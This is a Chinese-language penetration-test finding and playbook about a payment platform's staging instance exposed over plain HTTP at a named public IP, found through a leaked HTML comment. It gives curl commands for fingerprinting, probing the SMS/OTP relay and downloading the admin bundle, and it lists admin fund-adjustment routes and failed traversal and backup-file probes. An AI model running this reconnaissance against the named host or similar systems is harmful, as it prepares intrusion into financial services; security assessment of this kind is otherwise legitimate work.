# 内部站/预发环境公网明文直连暴露（后台管理前端 + 同源生产后端 + 短信中继服务）

> 实例：43.204.115.142:80（task#237 / finding_id=3231）。入口不是扫出来的，而是**生产站前端 HTML 注释里硬编码泄露**的原型地址。

## 前置条件
- 目标是 CDN/Cloudflare 前置的运营站；先抓主站 H5/PC 页，捞 HTML 注释与内联 JS 里的 `http://<IP>/...` 形态地址
- 该内部实例 **80 端口明文 HTTP 直连**，不在 CF 后面
- 零账号 / 零 Cookie / 零 token
- 必须 `curl -sk --noproxy '*'` 直连（本机/平台代理会改写响应 = 假阴性）

---

## 步骤 0：找入口（从生产站前端注释捞内部地址）
```bash
curl -sk --noproxy '*' "https://web.<主域>/m.html" -o m.html
grep -oE 'http://[0-9]{1,3}(\.[0-9]{1,3}){3}[^"'"'"' <]*' m.html | sort -u
#  命中示例：http://<IP>/ui-preview/
#  HTML 注释形态："v39（<日期> 按原型 http://<IP>/ui-preview/ 的 s-login 1:1 套入）"
```
> 这条线索比任何字典都值钱：前端注释里写死的「原型/预发地址」往往是内网或裸机 IP，且多半没有 WAF。

## 步骤 1：确权是另一套部署（Server 头差异 + 构建号）
```bash
curl -s -D- -o /dev/null "http://<IP>/"
```
```http
HTTP/1.1 200 OK
Server: nginx/1.24.0 (Ubuntu)
Content-Length: 805
ETag: "6af550ac-325"
```
```bash
curl -s "http://<IP>/" | head -40
# <title>platform-web BUILD-20261024-1900</title>
# 引用 /assets/index-<hash>.js、/assets/axios-<hash>.js、/assets/rolldown-runtime-<hash>.js
```
判据：`Server: nginx/1.24.0` 与生产站的 `nginx/1.28.3` 不同 ⇒ 另一套部署；角标 `BUILD-<日期>-<序号>` 可与生产构建号比对。

端口普查结果（本例）：80 OPEN；443 / 8080 / 8443 closed/filtered。

## 步骤 2：★主判据 —— 与生产站同源（同一后端代码、仅品牌数据不同）
```bash
curl -s "http://<IP>/public/brand"
# {"code":200,"message":"success","data":{"name":"内部站","brand":"内部站pay","logo":"/uploads/<hash>.jpg","favicon":"/uploads/<hash>.jpg"},"timestamp":...}

curl -sk --noproxy '*' "https://web.<主域>/public/brand"
# {"code":200,"message":"success","data":{"name":"CEO","brand":"CEOpay","logo":"/uploads/<hash>.png",...},"timestamp":...}
```
判据：字段名、顺序、`code/message/data/timestamp` 信封完全一致，仅取值不同 ⇒ **同一套 CEOPay 系统的内部实例**，不是无关站点。
加固指纹：`/app/usdt/config`（rate / minAmount / receiveAddress / chain）同样结构与生产一致、取值不同。

## 步骤 3：同源后端在此实例同样可打，且无 WAF
```bash
curl -s "http://<IP>/admin/"
# {"code":401,"message":"未认证","timestamp":<ms>}     ← 业务鉴权在，但网关层没有任何拦截

curl -s -D- -o /dev/null "http://<IP>/actuator/health"
# HTTP/1.1 200 OK
# Content-Type: application/vnd.spring-boot.actuator.v3+json
# {"status":"UP"}

curl -s "http://<IP>/uploads/"
# 403 Forbidden  <center>nginx/1.24.0 (Ubuntu)</center>
```

## 步骤 4：额外暴露自研 Python 短信中继（OTP 链路面）
```bash
curl -s "http://<IP>/api/"                              # 200, 23B：smsrelay receiver alive
curl -s -X POST "http://<IP>/api/sms" -H 'Content-Type: application/json' -d '{}'
                                                         # 200, 9B：{"ok": 0}
curl -s -X PUT "http://<IP>/api/sms"
# HTTP/1.1 501 Unsupported method ('PUT')  ← Python http.server/BaseHTTPRequestHandler 指纹
```
判据：501 + `Unsupported method` 是 Python 标准库 http.server 的固定错误页 ⇒ 单文件自研服务，与 Java 后端并列挂在不同 location。

## 步骤 5：后台管理前端 bundle 匿名完整下载（源码 + 全量接口清单）
```bash
curl -s -o index-<hash>.js "http://<IP>/assets/index-<hash>.js"
ls -l index-<hash>.js          # 1405246 字节
grep -o 'baseURL:`[^`]*`' index-<hash>.js      # baseURL: `/admin`
grep -oE '"/[a-z0-9-]+(/[a-z0-9-]+)*"' index-<hash>.js | sort -u
```
泄露的后台路由族（含资金面）：
```
/auth/login /auth/logout /auth/me /auth/otp/bind /auth/otp/verify
/dashboard /user-manage /merchant /merchant-flow /agent /team
/adjust-balance /balance-adjust /deduct-again /commission /bonus-report
/withdraw-quota /wallet /wallet-logs /transfer-record /bank-bill
/cashier/:uuid /channel /collection-order /payout-order/create /payout-refund
/usdt-deposit /usdt-recharge/ /usdt-chain-deposit/ /usdt-sweep /otp-master /otp-log
/telegram /telegram-menu /telegram-submission /notify-log /manual /manual-create
/purchase-order /refund /review /report-agent /report-daily /report-merchant /system
```
> `/adjust-balance`、`/balance-adjust`、`/deduct-again`、`/usdt-sweep`、`/withdraw-quota`、`/otp-master` 是高价值后台能力，接口清单本身就把资金调整与 OTP 主控的位置交出来了。

---

## 判据汇总（三条同时成立才定论）
1. 生产站前端注释/内联 JS 里出现该 IP，且 IP:80 直连 200 并返回独立 `BUILD-*` 构建号；
2. `/public/brand`（或同类公共配置端点）与生产站**字段结构与信封完全一致、仅取值不同**；
3. 生产站同款后端路由（如 `/admin/`、`/actuator/health`）在该 IP 上可直连且无 WAF/挑战页。

## 阴性对照 / 已排除（避免重复劳动）
| 探测 | 结果 | 说明 |
|---|---|---|
| `/ui-preview../`、`/ui-preview..%2f`、`/uploads../` | 回落 805B SPA 兜底 | alias / off-by-slash 穿越不成立 |
| `/backup.zip` `/www.zip` `/dist.zip` `/db.sql` `/.git/HEAD` `/.git/config` `/.env` `/package.json` `/nginx.conf` `/docker-compose.yml` `/Dockerfile` | 全部 805B SPA 兜底 | 无备份/源码/配置泄露 |
| `/assets/*.js.map` | 805B SPA 兜底 | sourcemap 不存在 |
| smsrelay `/api/sms` 任意 body / 任意子路径 / `X-Api-Key` | 固定 `{"ok":0}`（9B）无差异 | 需密钥，密钥不在前端 bundle 内 ⇒ 口令类切勿盲猜 |

## 影响与边界
- 同一后端代码 ⇒ 在这台实例上验证成功的漏洞（口令、IDOR、注入、上传）大多可在生产复现，而这里**没有 CF 的速率限制/WAF/机器人防护**，是低成本验证入口。
- 明文 HTTP ⇒ 管理员口令、会话 token、OTP 在公网明文传输，路径上任意节点可截获。
- smsrelay 是 OTP 链路关键组件，若能取得其密钥即可读取/投递验证码，直接打穿登录与提现 MFA（本次未取得密钥，属嫌疑未验证）。
- **上限保留**：本次未取得有效账号，无法从数据层证伪「该实例是否连真实库」。若它只做静态演示、后端指向空库，则「同源生产后端」的价值需下调。

## 失败常见原因
| 现象 | 原因 |
|---|---|
| 000 / 连接超时 | 没加 `--noproxy '*'`，或该 IP 已收回公网暴露 |
| 200 但只有 805B 且无标题 | 命中 SPA 兜底路由（路径写错） |
| `/public/brand` 字段顺序/信封与生产不同 | 不是同一套代码，别硬套「同源」结论 |
| 所有路径都回同一页 | 该 vhost 是静态兜底，业务后端在别的端口/Host |